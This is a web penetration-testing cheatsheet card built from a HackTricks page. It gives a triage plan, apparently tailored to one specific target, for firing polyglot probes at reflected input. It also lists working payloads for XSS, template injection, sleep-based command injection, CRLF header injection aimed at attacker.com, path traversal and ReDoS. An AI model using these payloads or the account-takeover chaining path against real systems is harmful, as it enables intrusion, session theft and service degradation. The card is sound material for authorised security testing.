# Reflecting Techniques — PoCs & Polyglots Cheatsheet

`pentesting-web/pocs-and-polygloths-cheatsheet/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/pocs-and-polygloths-cheatsheet/README.md)

> A fast reflection-testing cheatsheet: polyglot strings and per-class basic probes to fire at any point where user input is reflected into a response, to triage which injection class fires.

## Fire when you see (fingerprints)
- any parameter/header value reflected verbatim into HTML, headers, JS, templates or redirects
- reflected input in a Location/redirect header (CRLF, open-redirect)
- reflected input echoed in page title/body (dangling markup, XSS)
- file-path-shaped parameters (?file=, ?page=, ?template=)
- math marker 49 appearing where {{7*7}}/${7*7}/<%=7*7%> was submitted (CSTI/SSTI)
- time delay on sleep-based polyglot (command injection)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* a param/header value echoed into a response · *do:* submit a unique sentinel (e.g. `zq91x`) through each candidate param and locate it in the raw response (HTML body, attribute, JS string, page title, or Location header) · *expect:* sentinel reflected un-canonicalised · *→* pass: P1 · fail: no verbatim reflection → class not present on this surface, stop.
- [P0.2] proxy on; anon + controlled-authed session; baseline the request. Delivery for this target: verb-dispatcher is **form-encoded** and `$.param` never omits a key (hand-delete keys at the wire); read `ig-usid` from the preceding GET for any POST verb. **Floor/cache:** CF strips the query string from the `www` cache key — use a distinct locale path per probe (`/en/…`, `/fr/…`) so reflections neither collapse onto nor poison one shared cache entry.

**P1 · Surface mapping**
- [P1.1] Body/attr/JS reflected params on `www` — incl. the known live client-`eval` sink `?wiz_product|esv_product|utm_product=@js:…` (unauth, single GET, no CSP, f/#13100531); plus any search/title/filter param echoed to the page.
- [P1.2] Header-reflected params → CRLF/open-redirect candidates (login/redirect flows). Skip `after_signup` (302-discards off-origin — known-neutralised).
- [P1.3] **Authed form surface (the mapping gap)** — reflected fields in `edit_user_data`/`report`/`contact`/`supportThread`; prime net-new targets (note `igSanitizeHtml` escapes `&<>` but NOT quotes).

**P2 · Detection probes**
- [P2.1] *do:* fire the master all-in-one polyglot (see Payloads) once into the reflected sink · *expect:* observe which class trips — `49` rendered (SSTI/CSTI), response delay (CMDi), split header/injected `Location` (CRLF), file contents like `/etc/hosts` (LFI), OOB collaborator hit (SSRF/redirect), or script/handler execution (XSS) · *→* pass: branch to the matching P3 · fail: next param.
- [P2.2] *do:* targeted XSS — fire the quote/attribute-breakout variant (`" onmouseover=` / `" onclick=`, see Payloads) exploiting the `igSanitizeHtml` quote gap · *expect:* quote survives, event handler parses in-context · *→* pass: P3.
- [P2.3] *do:* **ReDoS** — one low-volume request with a catastrophic-backtracking string (`((a+)+)+$`, see Payloads) against a regex-validated field · *expect:* single-request latency rising vs baseline · *→* pass: P3 (record the trend). **Floor:** one shot, note the timing trend, **STOP** — never loop or scale; do not degrade availability.

**P3 · Confirmation**
- [P3.1] *do:* for the class that tripped, re-send baseline vs one-changed-variable (`{{7*7}}`→`{{7*8}}` expecting `49`→`56`; or `sleep(5)`→`sleep(0)` expecting delay→none) · *expect:* output tracks the changed input deterministically · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* this card is triage-only — promote the confirmed class to its dedicated card and run that ladder (CSTI→client-side-template-injection-csti, XSS→xss-cross-site-scripting, CRLF→crlf-0d-0a, LFI→file-inclusion, CMDi→command-injection) · *expect:* a context-specific payload lands a real primitive there · *→* pass: P5. **Floor:** stop each class at its benign one-shot proof.

**P5 · Escalation & chaining**
- [P5.1] name the pivot to Related: reflected-`@js:`/XSS in `www` → native `IGABridge` (`postMessageToAppHandler`) inside the app WebView → see postmessage-vulnerabilities; XSS → same-origin OAuth-dialog read → ATO (open-redirect/ssrf + account-takeover); CRLF → cache poisoning. Pivot condition = the matched class confirms in P3.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline + modified request/response, the single changed variable, and a class-fire screenshot/HAR (video PoC preferred per intake). Run the 8-gate; severity = the demonstrated class ceiling — a bare reflection is Info until a class lands.

**P7 · Write-back**
- record per class: confirmed / refuted / blocked-by-control + evidence ref to this card's results and engagement memory. SSTI/CSTI/SSRF/unauth-LFI are refuted estate-wide — only a NEW authed sink revives them; log refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** this is a TRIAGE card — it carries NO oracle of its own (a bare reflection is Info); the deterministic signal is per-MATCHED-class, observed by that class's validator on a clean replay with one variable changed — SSTI/CSTI `{{7*7}}`→`49` (and `{{7*8}}`→`56`); CMDi a repeatable dose-responsive delay (`sleep 9`/`sleep 5` vs `sleep 0`) or an OOB token; CRLF an injected `Location`/split response on a FRESH connection; LFI a benign file (`/etc/hosts`, `/etc/hostname`) returned verbatim and consistent across depth; open-redirect/SSRF the `Location`/egress carrying the attacker origin or a unique-token OOB from the egress IP; ReDoS a single-request latency rise vs baseline; XSS a benign DOM marker EXECUTING in the broken-out context (not payload-appears-in-HTML); SSI/ESI the directive evaluated. The polyglot says WHICH class tripped; confirmation is always the matched class's own oracle.
- **Success shapes:** the master polyglot covers SSTI/CSTI (`49`), CMDi (`;sleep${IFS}9` / metachar + time delay), CRLF (`%0d%0aLocation:` / split), LFI (`/etc/hosts`, `C:/windows/system32/drivers/etc/hosts`, UNC `\\collab/mal.php`), open-redirect/SSRF (`www.whitelisted.com.evil.com`, `//google.com`, `javascript:alert(1)`), ReDoS (`(\w*)+$`, `([a-zA-Z]+)*$`, `((a+)+)+$`), SSI/ESI (`<!--#echo-->` / `<esi:include>`), XSS context-breakout (`</noscript></title></textarea></style></template></noembed></script>`→`<svg onload>`/`onmouseover`). Per the raw page it DELIBERATELY omits Content-Type-dependent injections (XXE, DB-specific SQLi/NoSQLi) — their absence is expected, not a negative; each class's full per-engine/sink success set lives on its dedicated card.
- **Benign proof (floor):** stop each class at its benign one-shot proof — a DOM marker not `alert()`, one bounded sleep, one OOB token, a benign non-secret file, `Location`-only for redirect; ⚠ ReDoS = ONE low-volume request, note the timing trend, STOP (never loop/scale — no availability degradation).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: a bare reflection is Info — severity = the demonstrated CLASS ceiling, set on the promoted class's own card; this triage card never sets a band itself.
- **Fallback:** deterministic per matched class (math eval / timing / OOB / verbatim file / Location-split / DOM-exec); the "reads-as-injected" cosmetic sub-case (dangling-markup / content-spoof) with no executing marker → LLM-judge on the raw rendered response only, flagged judge-confirmed.

**Dedup:** mixed · dedup follows the PROMOTED class's policy — per-input for XSS/CMDi/CSTI/LFI (per reflected param), collapse-by-root-cause for a systemic reflector / verbose-error class · key = {reflected param × route-template × matched class} (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Submit the single master polyglot (line covering SSTI/CMDi/CRLF/XSS/LFI/redirect) and observe which class fires
- CSTI/SSTI: submit {{7*7}} [7*7] ${7*7} <%= 7*7 %> ${{7*7}} #{7*7} and look for 49 in output
- Command injection: ;ls ||ls; `ls` $(ls) %0Als, and sleep-based polyglots to time blind
- CRLF: inject %0d%0a-prefixed header payloads and check for split headers / injected Location
- File inclusion/traversal: /etc/passwd, ../../../../etc/hosts, Windows hosts path, UNC \\collab/mal.php
- Open redirect/SSRF: www.whitelisted.com.evil.com, //google.com, javascript:alert(1)
- ReDoS: catastrophic-backtracking strings to detect regex DoS
- SSI/ESI: inject <!--#echo--> / <esi:include> directives
- XSS: context-breaking polyglots that escape tag/attribute/script/comment contexts


## Exploitation
- Pick the class that reflected, then pivot to that class's dedicated page for context-specific payloads
- Use the all-in-one polyglot to cover many classes in a single request where request budget is limited
- Context-breakout XSS polyglots close </noscript></title></textarea></style></template></noembed></script> then inject <svg onload>/onmouseover


## Payloads
```
{{7*7}}${7*7}<%= 7*7 %>${{7*7}}#{7*7}${{<%[%'"}}%\
1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/
%0d%0aLocation:%20http://attacker.com
%3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert(document.domain)%3C/script%3E
javascript:"/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><html \" onmouseover=/*<svg/*/onload=alert()//>
-->'"/></sCript><deTailS open x=">" ontoggle=(confirm)``>
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
';alert(String.fromCharCode(88,83,83))//...</SCRIPT>
../../../../../../etc/hosts  ·  C:/windows/system32/drivers/etc/hosts  ·  \\collab.burpcollab.com/mal.php
www.whitelisted.com.evil.com  ·  //google.com  ·  javascript:alert(1)
(\w*)+$  ·  ([a-zA-Z]+)*$  ·  ((a+)+)+$   (ReDoS)
```


## Notes
- Explicitly NOT a comprehensive test suite — a triage/fast-summary aid; follow the linked class page for real validation
- Intentionally omits Content-Type-dependent injections (XXE, DB-specific SQLi/NoSQLi) because they depend on request format/backend
- Sources: PayloadsAllTheThings, PortSwigger Web Security Academy, OWASP WSTG


## Related
- client-side-template-injection-csti.md
- command-injection.md
- crlf-0d-0a.md
- file-inclusion/
- open-redirect.md
- ssrf-server-side-request-forgery/
- regular-expression-denial-of-service-redos.md
- server-side-inclusion-edge-side-inclusion-injection.md
- ssti-server-side-template-injection/
- xslt-server-side-injection
- xss-cross-site-scripting/

